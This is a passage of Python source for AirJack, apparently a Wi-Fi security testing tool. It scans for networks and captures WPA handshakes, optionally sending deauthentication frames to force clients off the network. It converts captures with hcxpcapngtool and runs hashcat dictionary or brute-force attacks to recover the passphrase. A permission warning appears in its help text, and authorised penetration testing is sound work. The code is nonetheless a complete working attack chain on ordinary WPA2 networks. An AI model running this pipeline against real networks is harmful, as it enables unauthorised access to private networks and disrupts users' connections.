                    print("\n⚠️  Passive mode (no deauth): waiting for a client to "
                          "(re)connect. Use -d to speed this up.")
                print(f"\nInterface: {iface}   Channel: {ch}   "
                      f"Timeout: {format_duration(capture_timeout_seconds)}")
                print("Press Ctrl+C to abort capture")
                print("=" * 70 + "\n")
                try:
                    ok = self.linux_wifi.capture_handshake(
                        iface, bssid, ch, self.capture_file,
                        timeout=capture_timeout_seconds, deauth=self.args.deauth,
                    )
                except Exception as e:  # noqa: BLE001
                    self.log.error(f"scapy capture failed: {e}")
                    return False
                if not ok:
                    return False
                return self._convert_to_hashcat()

            # Explain what's happening
            print("\n" + "="*70)
            print("Waiting for WPA Handshake")
            print("="*70)
            print("\nAirSnare is now listening for a handshake. This happens when:")
            print("  1. A client connects to the network")
            print("  2. A client reconnects after disconnection")

            if not self.args.deauth:
                print("\n⚠️  Deauth is DISABLED (passive mode — the default)")
                print("  - Waiting passively for clients to connect naturally")
                print("  - This can take 5-30 minutes or longer")
                print("  - Recommendation: Enable deauth with -d for faster capture")
                print("    (not supported on Apple Silicon built-in Wi-Fi)")
            else:
                print("\n✓ Deauth is ENABLED")
                print("  - Actively disconnecting clients to force reconnection")
                print("  - Handshake should be captured within 1-5 minutes")
                # Warn on Apple Silicon macOS — built-in Wi-Fi does not support pcap_inject().
                # Note: platform.machine() == 'arm64' also matches Linux ARM (Raspberry Pi),
                # so the additional Darwin check is required to avoid false positives.
                if platform.system() == 'Darwin' and platform.machine() == 'arm64':
                    print("\n⚠️  WARNING: Apple Silicon detected")
                    print("  Packet injection (deauth) is NOT supported on the built-in Wi-Fi")
                    print("  adapter of Apple Silicon Macs. AirSnare will likely exit with an")
                    print("  injection error.")
                    print("  → Use passive mode (omit -d) or an external USB Wi-Fi adapter.")

            print("\nPress Ctrl+C to abort capture")
            print("="*70 + "\n")

            # Build the command with verbose output
            channel_number = None
            try:
                if hasattr(channel, 'channelNumber'):
                    cn_attr = channel.channelNumber
                    channel_number = cn_attr() if callable(cn_attr) else cn_attr
                elif isinstance(channel, int):
                    channel_number = channel
            except Exception:
                channel_number = None

            # Linux: the external backends use libpcap RFMON, which fails on
            # mac80211 drivers (e.g. mt7921: "device doesn't support monitor
            # mode"). Put the interface into monitor mode + target channel via
            # iw ourselves and pass -M so the backend reuses that monitor
            # interface instead of trying to set RFMON itself.
            linux_monitor = not self.is_macos
            if linux_monitor:
                if not self.linux_wifi.enter_monitor(iface):
                    self.log.error(f"Could not put {iface} into monitor mode.")
                    return False
                if channel_number:
                    self.linux_wifi.set_channel(iface, channel_number)

            # On macOS, CoreWLAN already set the channel before this subprocess
            # starts (see setWLANChannel_error_() call above).  Passing -c to
            # the capture tool triggers its own channel-setting logic which
            # calls networksetup / airport — both removed / broken on macOS 15+.
            # Skip -c on macOS; the interface is already on the right channel.
            # On Linux iw already set the channel, so skip -c there too.
            pass_channel = (channel_number and platform.system() != 'Darwin'
                            and not linux_monitor)

            if self.capture_tool == 'zizzania':
                cmd = [
                    'sudo', self.capture_path,
                    '-i', iface,
                    '-b', bssid,
                    '-w', self.capture_file,
                ]
                if pass_channel:
                    cmd.extend(['-c', str(channel_number)])
                if not self.args.deauth:
                    cmd.append('-n')  # passive mode -> no deauth
                if self.args.verbose:
                    cmd.append('-v')
            else:
                cmd = [
                    'sudo', self.capture_path,
                    '-i', iface,
                    '-b', bssid,
                    '-w', self.capture_file,
                ]
                if pass_channel:
                    cmd.extend(['-c', str(channel_number)])
                if not self.args.deauth:
                    # Passive mode: pass -n and nothing deauth-related.
                    #
                    # AirSnare auto-loads ~/.airsnarerc and checks the -n/deauth
                    # conflict on the *resulting* state, not just on CLI flags.
                    # A user's rc that carries active-mode deauth tuning
                    # (deauth_count/attempts/interval — exactly the file AirJack
                    # users keep for active mode) therefore makes AirSnare abort
                    # with "-d/-a/-t conflict with -n" even though AirJack passed
                    # only -n. --config does not override the auto-loaded rc.
                    #
                    # Run AirSnare with an empty HOME so no rc is loaded and it
                    # falls back to its built-in (deauth-free) defaults. This is
                    # scoped to passive mode and never touches the user's rc.
                    clean_home = tempfile.mkdtemp(prefix='airjack-home-')
                    cmd[1:1] = ['env', f'HOME={clean_home}']
                    cmd.append('-n')
                # AirSnare default log level is ERROR (0); -v raises it to INFO (1)
                # which is required to see "New client" and "^_^ Full handshake" events.
                # With AirJack verbose, add -vvv to also see deauth debug messages.
                if self.args.verbose:
                    cmd.append('-vvv')
                else:
                    cmd.append('-v')

            # Linux: reuse the monitor interface iw already set up (both
            # backends accept -M = "do not set RFMON myself").
            if linux_monitor:
                cmd.append('-M')

            if self.args.verbose:
                self.log.debug(f"Running command: {' '.join(cmd)}")

            # Cache sudo credentials before we lose the controlling terminal.
            # start_new_session=True (used below) calls setsid(), which detaches
            # the child from the controlling tty so sudo cannot prompt for a
            # password.  Running "sudo -v" here — while we still own the tty —
            # refreshes the credential cache so the subsequent sudo invocation
            # succeeds without prompting.
            self.log.info("Requesting sudo credentials for capture tool...")
            ret = subprocess.run(['sudo', '-v'])
            if ret.returncode != 0:
                self.log.error("sudo authentication failed; cannot start capture.")
                return

            # Launch AirSnare and stream its output.
            #
            # Design note — why a reader thread instead of readline() in a loop:
            # readline() is a blocking call. During passive captures with no nearby
            # clients, AirSnare can run silently for minutes. A blocking readline()
            # in the main loop makes the timeout check unreachable and causes the
            # tool to appear frozen. A daemon reader thread drains stdout into a
            # queue; the main loop uses queue.get(timeout=0.5) which unblocks every
            # 0.5 s so the elapsed-time check always fires on schedule.
            # Treat an external SIGTERM like Ctrl-C so it also unwinds through
            # the finally below (which tears down the capture group) instead of
            # killing us outright and orphaning the backend in monitor mode.
            process = None
            progress = None   # optional rich live status; stopped in finally
            prev_sigterm = signal.getsignal(signal.SIGTERM)

            def _sigterm_handler(signum, frame):
                raise KeyboardInterrupt

            signal.signal(signal.SIGTERM, _sigterm_handler)
            try:
                process = subprocess.Popen(
                    cmd,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,  # merge stderr into stdout pipe
                    text=True,
                    bufsize=1,                 # line-buffered (requires text=True)
                    universal_newlines=True,
                    preexec_fn=os.setpgrp,     # new process group (not session) → killpg works, /dev/tty preserved for sudo
                )

                # Background reader thread: drain stdout → queue until EOF.
                output_queue: queue.Queue = queue.Queue()

                def _enqueue_output(stream: Any, q: queue.Queue) -> None:
                    """Push lines from *stream* to *q*; sentinel None signals EOF."""
                    try:
                        for raw in iter(stream.readline, ''):
                            q.put(raw)
                    finally:
                        q.put(None)  # EOF sentinel consumed by main loop

                reader = threading.Thread(
                    target=_enqueue_output,
                    args=(process.stdout, output_queue),
                    daemon=True,   # killed automatically when main thread exits
                )
                reader.start()

                # Session state for diagnostics and early-exit decisions.
                timeout_seconds = capture_timeout_seconds
                start_time = time.time()
                clients_seen: set = set()
                deauth_sent = 0
                handshake_found = False
                rc_conflict = False   # airsnare rc/-n deauth conflict seen?
                bss_seen = False      # did RFMON ever see the target AP's beacons?
                health_warned = False # one-shot "no beacons yet" warning fired?
                # If the AP's own beacons never show up within this window, RFMON
                # almost certainly failed to tune to the target channel (the usual
                # cause of a capture that waits the whole timeout seeing nothing).
                health_deadline = 60  # seconds

                print(f"[INFO] Capture timeout: {format_duration(timeout_seconds)}\n")

                # Optional live status (spinner + counters + elapsed). When rich
                # is absent, progress is None and emit() falls back to plain
                # print(), so output is identical to before. progress.stop() is
                # called from the finally block, guaranteeing cleanup on every
                # exit path (EOF, timeout, Ctrl-C/SIGTERM, unexpected exception).
                progress = self._capture_progress()
                task_id = None
                if progress is not None:
                    progress.start()
                    task_id = progress.add_task(
                        self._capture_status(clients_seen, deauth_sent,
                                             handshake_found, timeout_seconds)
                    )
                else:
                    # Without rich there is no live spinner, so announce the wait
                    # explicitly and emit a periodic heartbeat (below) instead.
                    print(f"[INFO] Waiting for a handshake "
                          f"(up to {format_duration(timeout_seconds)})...")
                last_heartbeat = 0.0  # seconds-elapsed of the last plain heartbeat

                def emit(text: str = "") -> None:
                    # markup/highlight off: backend lines contain '[' and ':'
                    # which rich would otherwise try to parse as markup.
                    if progress is not None:
                        progress.console.print(text, markup=False, highlight=False)
                    else:
                        print(text)

                # Main output/timeout loop.
                # queue.get(timeout=0.5) blocks for at most 0.5 s, so the elapsed
                # check fires every half-second even when AirSnare is quiet.
                while True:
                    elapsed = time.time() - start_time
                    remaining = timeout_seconds - elapsed
                    if progress is not None:
                        progress.update(
                            task_id,
                            description=self._capture_status(
                                clients_seen, deauth_sent, handshake_found,
                                remaining),
                        )
                    elif elapsed - last_heartbeat >= 30:
                        # Plain-text fallback: a line every ~30 s so the user
                        # sees the capture is still alive and counting down.
                        last_heartbeat = elapsed
                        print(self._capture_status(
                            clients_seen, deauth_sent, handshake_found, remaining))

                    # Early health check: with RFMON tuned to the right channel
                    # the AP's beacons produce a "BSS discovered" line within
                    # seconds. If none has appeared after health_deadline, the
                    # monitor-mode tune almost certainly did not take — warn once
                    # instead of silently burning the whole timeout.
                    if (not bss_seen and not health_warned
                            and elapsed > health_deadline):
                        health_warned = True
                        emit(f"\n⚠️  No beacons from the target AP after "
                             f"{int(elapsed)}s — monitor mode may not have tuned "
                             "to the right channel.")
                        emit("   This is a known macOS RFMON quirk, not the wait "
                             "time you chose. If nothing appears soon, press "
                             "Ctrl+C and re-run (select the network again).")

                    if elapsed > timeout_seconds:
                        emit(f"\n[TIMEOUT] Capture exceeded {format_duration(timeout_seconds)}")
                        emit("\n" + "="*70)
                        emit("Diagnostics:")
                        emit("="*70)
                        emit(f"  • Clients discovered: {len(clients_seen)}")
                        emit(f"  • Deauth frames sent: {deauth_sent}")
                        emit(f"  • Handshake captured: {handshake_found}")

                        emit(f"  • Target AP beacons seen: {bss_seen}")

                        if not bss_seen:
                            emit("\n⚠️  WARNING: The target AP's beacons were never seen!")
                            emit("  Monitor mode most likely failed to tune to the")
                            emit("  channel — the capture ran but heard nothing. This is")
                            emit("  a macOS RFMON quirk and is unrelated to the wait time.")
                            emit("  Fix: re-run and select the network again; if it keeps")
                            emit("  happening, power-cycle Wi-Fi or reboot to reset the card.")
                        elif deauth_sent == 0 and self.args.deauth:
                            emit("\n⚠️  WARNING: No deauth frames were sent!")
                            emit("  Possible causes:")
                            emit("  1. AirSnare lacks permissions for packet injection")
                            emit("  2. macOS interface doesn't support injection")
                            emit("  3. Clients are not responding to deauth")
                        elif len(clients_seen) == 0:
                            emit("\n⚠️  WARNING: No clients discovered!")
                            emit("  The network may have no active clients")
                        else:
                            emit("\n⚠️  Clients seen but no handshake captured")
                            emit("  Possible causes:")
                            emit("  1. Clients are not reconnecting")
                            emit("  2. Handshake packets are being missed")
                            emit("  3. Network uses WPA3-only (not supported)")

                        emit("\nRecommendations:")
                        emit("  • Try again during peak hours (more client activity)")
                        emit("  • Ensure you're close to the access point")
                        emit("  • Check if network is WPA2 (not WPA3-only)")
                        emit("="*70)

                        # Teardown is handled by the finally block below.
                        return False

                    # Try to fetch the next line; yield control after 0.5 s if
                    # no output arrived (allows the timeout check above to fire).
                    try:
                        raw_line = output_queue.get(timeout=0.5)
                    except queue.Empty:
                        # No output yet; bail out if AirSnare already exited.
                        if process.poll() is not None:
                            break
                        continue

                    if raw_line is None:   # EOF sentinel from reader thread
                        break

                    line = raw_line.rstrip()
                    emit(f"[{self.capture_tool}] {line}")

                    # --- Parse AirSnare diagnostic output ---
                    #
                    # AirSnare writes to stderr; we redirect it to stdout via
                    # stderr=STDOUT. When output is a pipe (not a TTY), AirSnare
                    # omits ANSI colours, so prefixes are plain ASCII:
                    #
                    #   [+] message   INFO  level (visible with -v or higher)
                    #   [*] message   DEBUG level (visible with -vvv or higher)
                    #   [!] message   ERROR level (always visible)
                    #
                    # Source references are to the AirSnare C source.

                    # "[+] New client AA:BB:CC:DD:EE:FF @ CC:DD:... $'SSID'"
                    # dissector.c: zz_info("New client %s @ %s $'%s'", station, bssid, ssid)
                    # parts[3] is the station MAC address.
                    # "[+] BSS discovered AA:BB:CC:DD:EE:FF $'SSID'" — proves
                    # RFMON is capturing the AP's beacons on the right channel.
                    if 'BSS discovered' in line:
                        bss_seen = True

                    # "[+] New client AA:BB:CC:DD:EE:FF @ CC:DD:... $'SSID'"
                    if 'New client' in line:
                        bss_seen = True  # a client implies we are on the AP too
                        parts = line.split()
                        if len(parts) >= 4:
                            clients_seen.add(parts[3])

                    # "[*] Deauthenticating AA:BB:... @ CC:DD:..."
                    # killer.c: zz_debug("Deauthenticating %s @ %s", station, bssid)
                    # Only visible when -vvv is passed (DEBUG level).
                    elif 'Deauthenticating' in line:
                        deauth_sent += 1

                    # "[+] ^_^ Full handshake for AA:BB:... @ CC:DD:... $'SSID'"
                    # "[+] ^_^ PMKID for AA:BB:... @ CC:DD:... $'SSID': WPA*01*..."
                    # dissector.c: zz_info("^_^ Full handshake ...") / zz_info("^_^ PMKID ...")
                    elif '^_^ Full handshake' in line or '^_^ PMKID' in line:
                        handshake_found = True
                        emit("\n✓ HANDSHAKE CAPTURED! Finishing capture...")

                    # "[!] Packet injection failed (...) — built-in Wi-Fi adapters on macOS
                    #      do not support monitor-mode injection; use passive mode (-n) or
                    #      an external USB adapter"
                    # killer.c: zz_error() on pcap_inject() failure
                    elif 'Packet injection failed' in line:
                        emit("\n⚠️  Packet injection not supported on this adapter.")
                        emit("   Use passive mode (remove -d flag) or an external USB Wi-Fi adapter.")
                        emit("   See: https://github.com/rtulke/airsnare#packet-injection-deauth")

                    # "[!] Options -d, -a, -t (deauth attacks) conflict with -n
                    #      (passive mode)" — AirSnare loaded deauth settings from a
                    # config file and refuses to combine them with passive mode.
                    elif 'conflict with -n' in line:
                        rc_conflict = True

                # AirSnare exited normally (EOF on stdout).
                return_code = process.wait()
                if return_code != 0:
                    self.log.error(f"AirSnare exited with code {return_code}")
                    if rc_conflict:
                        self.log.error(
                            "AirSnare loaded active-mode deauth settings from a "
                            "config file (e.g. ~/.airsnarerc) that conflict with "
                            "passive mode.")
                        self.log.error(
                            "Fix: comment out deauth_count/deauth_attempts/"
                            "deauth_interval in ~/.airsnarerc, or run with "
                            "--capture-tool zizzania.")
                    return False

            except KeyboardInterrupt:
                # Raised by Ctrl-C or by our SIGTERM handler above.
                self.log.warning("\nCapture interrupted — shutting down the capture backend...")
                return False
            finally:
                # Single teardown point for *every* exit path of the capture
                # loop — normal EOF, timeout, Ctrl-C/SIGTERM, or an unexpected
                # exception while parsing output. Restore the SIGTERM handler
                # first, then kill the whole capture process group so neither
                # sudo nor the backend is left behind with the interface stuck
                # in monitor mode.
                if progress is not None:
                    progress.stop()
                signal.signal(signal.SIGTERM, prev_sigterm)
                self._terminate_capture_process(process)
                if clean_home:
                    shutil.rmtree(clean_home, ignore_errors=True)
                # Linux: hand the interface back to managed mode so the user is
                # not left stranded in monitor mode after the backend exits.
                if linux_monitor:
                    self.linux_wifi.exit_monitor(iface)

            # Check if capture file was created
            if not exists(self.capture_file):
                self.log.error(f"Capture file was not created: {self.capture_file}")
                self.log.error("This may indicate that no handshake was captured.")
                return False

            return self._convert_to_hashcat()

        except Exception as e:
            self.log.error(f"Error during capture: {e}")
            return False

    def _convert_to_hashcat(self) -> bool:
        """Convert self.capture_file (pcap) to self.hashcat_file via hcxpcapngtool.

        Shared by every capture backend (macOS AirSnare/zizzania, Linux
        AirSnare/zizzania, Linux scapy) — the pcap format is identical.
        """
        # hcxpcapngtool path was resolved in setup_tools() at startup to avoid
        # discovering a missing binary after a 10-minute capture session.
        self.log.info("Converting capture to hashcat format...")
        conv_cmd = [self.hcxpcapngtool_path, '-o', self.hashcat_file, self.capture_file]

        if self.args.verbose:
            self.log.debug(f"Running command: {' '.join(conv_cmd)}")

        process = subprocess.run(
            conv_cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True
        )

        if process.returncode != 0:
            self.log.error(f"Conversion error: {process.stderr}")
            return False

        # Verify the hashcat file was created
        if not exists(self.hashcat_file):
            self.log.error(f"Hashcat file was not created: {self.hashcat_file}")
            self.log.error("Possible reasons:")
            self.log.error("1. No valid handshake was captured in the pcap file")
            self.log.error("2. The capture file format is incorrect")
            self.log.error("3. hcxpcapngtool encountered an error")
            if self.args.verbose:
                self.log.error(f"hcxpcapngtool output: {process.stdout}")
            return False

        self.log.info("Handshake ready for cracking.")
        return True

    def crack_capture(self) -> bool:
        """Crack the captured handshake.
        
        Returns:
            bool: True if successful, False otherwise
        """
        # Check if the handshake file exists. Skipped in dry-run: capture was
        # simulated and never produced one, so demanding it here would abort the
        # simulated end-to-end flow before the dry-run short-circuits below.
        if not self.args.dry_run and not exists(self.hashcat_file):
            self.log.error(f"Capture file not found: {self.hashcat_file}")
            return False
            
        # Ask user to select a cracking method from menu
        if self.args.mode is None:
            options = PrettyTable(['Number', 'Mode'])
            modes = ['Dictionary', 'Brute-force', 'Manual']
            for i, mode in enumerate(modes):
                options.add_row([i + 1, mode])
            print("\n" + str(options))
            
            try:
                method = int(input('\nSelect an attack mode: '))
                if method < 1 or method > 3:
                    self.log.error("Invalid selection")
                    return False
            except ValueError:
                self.log.error("Invalid input. Please enter a number.")
                return False
        else:
            method = int(self.args.mode)

        self.crack_method = {1: 'Dictionary', 2: 'Brute-force', 3: 'Manual'}.get(method, 'Unknown')

        # Get the wordlist or pattern
        if method == 1:  # Dictionary attack
            if self.args.wordlist is None:
                wordlist = input('\nInput a wordlist path: ')
            else:
                wordlist = self.args.wordlist

            if self.args.dry_run:
                self.log.info(f"DRY RUN: Would run hashcat dictionary attack using: {wordlist} (skipped)")
                return True

            if not exists(wordlist):
                self.log.error(f"Wordlist not found: {wordlist}")
                return False

            self.log.info(f"Starting dictionary attack using: {wordlist}")

            # Build command
            cmd = [self.hashcat_path, '-m', '22000', self.hashcat_file, wordlist]
            if self.args.optimize:
                cmd.append('-O')
                
            # Run hashcat for dictionary attack
            return self._run_hashcat(cmd)
            
        elif method == 2:  # Brute-force attack
            # Get the brute-force pattern
            if self.args.pattern is None:
                pattern = input('\nInput a brute-force pattern: ')
            else:
                pattern = self.args.pattern
                
            self.log.info(f"Starting brute-force attack using pattern: {pattern}")
            
            if self.args.dry_run:
                self.log.info("DRY RUN: Would run hashcat brute-force attack (skipped)")
                return True
                
            # Build command
            cmd = [self.hashcat_path, '-m', '22000', '-a', '3', self.hashcat_file, pattern]
            if self.args.optimize:
                cmd.append('-O')
                
            # Run hashcat for brute-force attack
            return self._run_hashcat(cmd)
            
        elif method == 3:  # Manual mode
            self.log.info(f"Manual mode selected. Run hashcat against: {self.hashcat_file}")
            print(f"\nRun hashcat against: {self.hashcat_file}")
            print(f"Example command: {self.hashcat_path} -m 22000 {self.hashcat_file} <wordlist>")
            return True
            
        return False
    
    def _run_hashcat(self, cmd: List[str]) -> bool:
        """Run hashcat with the given command.
        
        Args:
            cmd: Hashcat command to run
            
        Returns:
            bool: True if successful, False otherwise
        """
        if self.args.verbose:
            self.log.debug(f"Running command: {' '.join(cmd)}")

        def _invoke():
            # In verbose mode hashcat streams its own live status to the
            # terminal (stdout=None), so no spinner is drawn over it. Otherwise
            # stdout is captured and the run is silent — show progress feedback.
            return subprocess.run(
                cmd,
                stdout=subprocess.PIPE if not self.args.verbose else None,
                stderr=subprocess.PIPE,
                text=True
            )

        try:
            if not self.args.verbose and self.console is not None:
                # Spinner animates in a background thread while run() blocks.
                with self.console.status("[cyan]Running hashcat…[/]", spinner="dots"):
                    process = _invoke()
            else:
                if not self.args.verbose:
                    self.log.info("Running hashcat; this may take a while...")
                process = _invoke()

            if process.returncode != 0 and process.returncode != 1:
                # Return code 1 is often used by hashcat to indicate normal completion
                self.log.error(f"Hashcat error (code {process.returncode}): {process.stderr}")
                return False

            # On success, recover the cracked passphrase (if any) so the report
            # can include and assess it.
            self.cracked_password = self._extract_cracked_password()
            return True

        except Exception as e:
            self.log.error(f"Error running hashcat: {e}")
            return False

    def _extract_cracked_password(self) -> Optional[str]:
        """Return the cracked passphrase from hashcat's potfile, or None.

        Queries ``hashcat -m 22000 <file> --show``. A 22000 line is
        ``*``-separated and carries no ``:``; hashcat appends ``:<passphrase>``,
        so everything after the first ``:`` is the passphrase (which may itself
        contain ``:``).
        """
        try:
            show = subprocess.run(
                [self.hashcat_path, '-m', '22000', self.hashcat_file, '--show'],
                stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, timeout=30,
            )
        except Exception as e:
            self.log.debug(f"Could not query hashcat for the cracked password: {e}")
            return None
        for line in show.stdout.splitlines():
            line = line.strip()
            if ':' in line:
                return line.split(':', 1)[1]
        return None

    def cleanup(self) -> None:
        """Clean up sensitive files."""
        if self.args.cleanup:
            sensitive_files = [self.capture_file, self.hashcat_file]
            for file in sensitive_files:
                if exists(file):
                    try:
                        os.remove(file)
                        self.log.info(f"Removed file: {file}")
                    except Exception as e:
                        self.log.error(f"Failed to remove {file}: {e}")
    
    def run(self) -> int:
        """Run the main program flow.

        Returns:
            int: Exit code (0 for success, non-zero for failure)
        """
        exit_code = 1  # Default to error

        try:
            # Request location permission for WiFi scanning
            if not self.request_location_permission():
                return 1

            # Scan for networks (with retry loop)
            recovered_wedged = False  # attempt interface recovery at most once
            while True:
                if not self.scan_networks():
                    # On macOS 15+/26 an empty scan is often not "no networks in
                    # range" but a Wi-Fi card left wedged in RFMON by an earlier
                    # run. Try to unwedge it once and rescan before giving up.
                    if (self.scan_found_nothing and not recovered_wedged
                            and self._is_macos_15_plus()):
                        recovered_wedged = True
                        self.log.warning(
                            "Scan returned nothing — the Wi-Fi interface may be "
                            "stuck in monitor mode from a previous run.")
                        if self._recover_wedged_interface():
                            self.log.info("Recovery attempted — rescanning...")
                            continue
                    return 1

                # Select a network
                network_idx = self.select_network()

                if network_idx == -2:
                    # User requested rescan
                    continue
                elif network_idx < 0:
                    # User canceled
                    return 1
                else:
                    # Valid selection, break out of loop
                    break

            # The report generator accumulates results across the run and is
            # only written out at the end if --export-format was given.
            report = ReportGenerator(self.args)
            report.add_network_data(self.networks)

            # Capture handshake
            selected_network = self.networks[network_idx]
            report.set_target_network(selected_network)
            self.log.info(f"Selected network: {selected_network['ssid']} ({selected_network['bssid']})")

            capture_start = time.time()
            if not self.capture_network(selected_network['bssid'], selected_network['channel_object']):
                return 1
            report.add_capture_info(self.capture_file, self.hashcat_file, time.time() - capture_start)

            # Crack the capture
            crack_start = time.time()
            if not self.crack_capture():
                return 1
            report.add_cracking_result(self.crack_method or 'Unknown',
                                       self.cracked_password,
                                       time.time() - crack_start)

            # Write the security report (no-op unless --export-format is set).
            try:
                report.generate_report()
            except Exception as e:
                self.log.warning(f"Could not generate report: {e}")

            # Clean up if requested
            self.cleanup()

            exit_code = 0  # Success
            return exit_code

        finally:
            # Always attempt reconnection if we disconnected
            if self.saved_ssid:
                print("\n" + "="*70)
                print("Reconnect to Original Network")
                print("="*70)
                print(f"\nYou were disconnected from: {self.saved_ssid}")
                print("Would you like to reconnect now? [Y/n]: ", end="", flush=True)

                try:
                    user_input = input().strip().lower()
                    # Default to yes if user just presses Enter
                    if user_input in ['', 'y', 'yes']:
                        self.reconnect_to_network(self.saved_ssid)
                    else:
                        print("Skipping reconnection - you can manually reconnect via System Settings")
                except (KeyboardInterrupt, EOFError):
                    print("\nSkipping reconnection - you can manually reconnect via System Settings")


def setup_argparse() -> argparse.ArgumentParser:
    """Set up argument parser with all available options.
    
    Returns:
        argparse.ArgumentParser: Configured argument parser
    """
    parser = argparse.ArgumentParser(
        description="AirJack is a WiFi Security Testing Tool for macOS",
        epilog="WARNING: Only use on networks you own or have explicit permission to test!"
    )
    
    # Config file options
    config_group = parser.add_argument_group('Configuration Options')
    config_group.add_argument('-c', '--config', 
                      help='Path to configuration file')
    config_group.add_argument('-C', '--create-config', metavar='PATH',
                      help='Create a default configuration file at the specified path')
    
    # Tool paths
    parser.add_argument('--hashcat-path', default=None,
                      help='Path to hashcat executable (default: from config or ~/hashcat/hashcat)')
    parser.add_argument('--airsnare-path', default=None,
                      help='Path to airsnare executable (default: from config or ~/airsnare/src/airsnare)')
    parser.add_argument('--zizzania-path', default=None,
                      help='Path to zizzania executable (default: from config or ~/zizzania/src/zizzania)')
    parser.add_argument('--capture-tool', choices=['scapy', 'airsnare', 'zizzania'], default=None,
                      help='Capture backend to use (default: airsnare/zizzania on macOS, '
                           'built-in scapy on Linux)')
    
    # Network selection
    parser.add_argument('-i', '--interface', default=None,
                      help='Network interface to use (default: from config or auto-detect)')
    parser.add_argument('-L', '--list-interfaces', action='store_true',
                      help='List detected Wi-Fi interfaces (and whether each is '
                           'CoreWLAN-scannable), then exit')
    parser.add_argument('-n', '--network-index', type=int, default=None,
                      help='Select network by index (skips interactive selection). '
                           'Note: the index is the position in the RSSI-sorted '
                           'list and varies between scans — prefer --bssid for '
                           'scripting.')
    parser.add_argument('-b', '--bssid', default=None, metavar='AA:BB:CC:DD:EE:FF',
                      help='Select the target by BSSID (stable across scans; '
                           'takes precedence over --network-index, skips '
                           'interactive selection)')

    # Capture options
    parser.add_argument('-d', '--deauth', action='store_true',
                      help='Enable deauthentication (default: from config or disabled)')
    parser.add_argument('--capture-file', default=None,
                      help='Output capture file (default: from config or capture.pcap)')
    parser.add_argument('--hashcat-file', default=None,
                      help='Output hashcat file (default: from config or capture.hc22000)')
    parser.add_argument('--wait', default=None, metavar='DURATION',
                      help='How long to wait for a handshake, e.g. 10m, 3h, 1d, 2w '
                           '(default: ask interactively; falls back to config or 10m)')
    
    # Cracking options
    parser.add_argument('-m', '--mode', type=int, choices=[1, 2, 3], default=None,
                      help='Attack mode: 1=Dictionary, 2=Brute-force, 3=Manual')
    parser.add_argument('-w', '--wordlist', default=None,
                      help='Path to wordlist for dictionary attack')
    parser.add_argument('-p', '--pattern', default=None,
                      help='Pattern for brute-force attack')
    parser.add_argument('-o', '--optimize', action='store_true',
                      help='Enable hashcat optimization (default: from config or disabled)')

    # Reporting options
    report_group = parser.add_argument_group('Reporting Options')
    report_group.add_argument('--export-format', choices=['json', 'csv', 'txt', 'html'], default=None,
                      help='Write a security report in the given format after the run')
    report_group.add_argument('--report-path', default=None,
                      help='Directory for the exported report (default: current directory)')

    # Misc options
    parser.add_argument('--auth-timeout', type=int, default=None,
                      help='Timeout for location authorization (default: from config or 60 seconds)')
    parser.add_argument('--cleanup', action='store_true',
                      help='Clean up sensitive files after completion (default: from config or disabled)')
    parser.add_argument('--dry-run', action='store_true',
                      help='Simulate actions without running external tools')
    parser.add_argument('--ignore-missing', action='store_true',
                      help='Ignore missing tools and continue')
    parser.add_argument('--no-banner', action='store_true',
                      help='Disable banner display')
    parser.add_argument('-v', '--verbose', action='store_true',
                      help='Enable verbose output (default: from config or disabled)')

    # Internal: monitor-mode BSSID recovery (re-invoked under sudo). Hidden.
    parser.add_argument('--mon-bssid-scan', action='store_true',
                      help=argparse.SUPPRESS)
    parser.add_argument('--mon-channels', default=None,
                      help=argparse.SUPPRESS)

    return parser


def main() -> int:
    """Main entry point for the program.
    
    Returns:
        int: Exit code (0 for success, non-zero for failure)
    """
    _fix_sudo_home()

    parser = setup_argparse()
    args = parser.parse_args()

    # Internal subcommand: run the monitor-mode BSSID scan (as root) and emit a
    # single JSON line for the parent process. Handled before anything prints.
    if getattr(args, 'mon_bssid_scan', False):
        return _run_mon_bssid_scan_cli(args)

    # Quick diagnostic: list interfaces and exit (no location prompt, no scan).
    if getattr(args, 'list_interfaces', False):
        return list_interfaces_report()

    # Handle config file creation if requested
    if args.create_config:
        config_manager = ConfigManager()
        if config_manager.create_default_config(args.create_config):
            print(f"Default configuration created at: {os.path.expanduser(args.create_config)}")
            return 0
        else:
            print(f"Failed to create configuration file at: {args.create_config}")
            return 1
    
    try:
        cracker = WiFiCracker(args)
        return cracker.run()
    except KeyboardInterrupt:
        print("\nOperation canceled by user.")
        return 1
    except Exception as e:
        print(f"Unhandled error: {e}")
        if hasattr(args, 'verbose') and args.verbose:
            import traceback
            traceback.print_exc()
        return 1


if __name__ == "__main__":
    sys.exit(main())
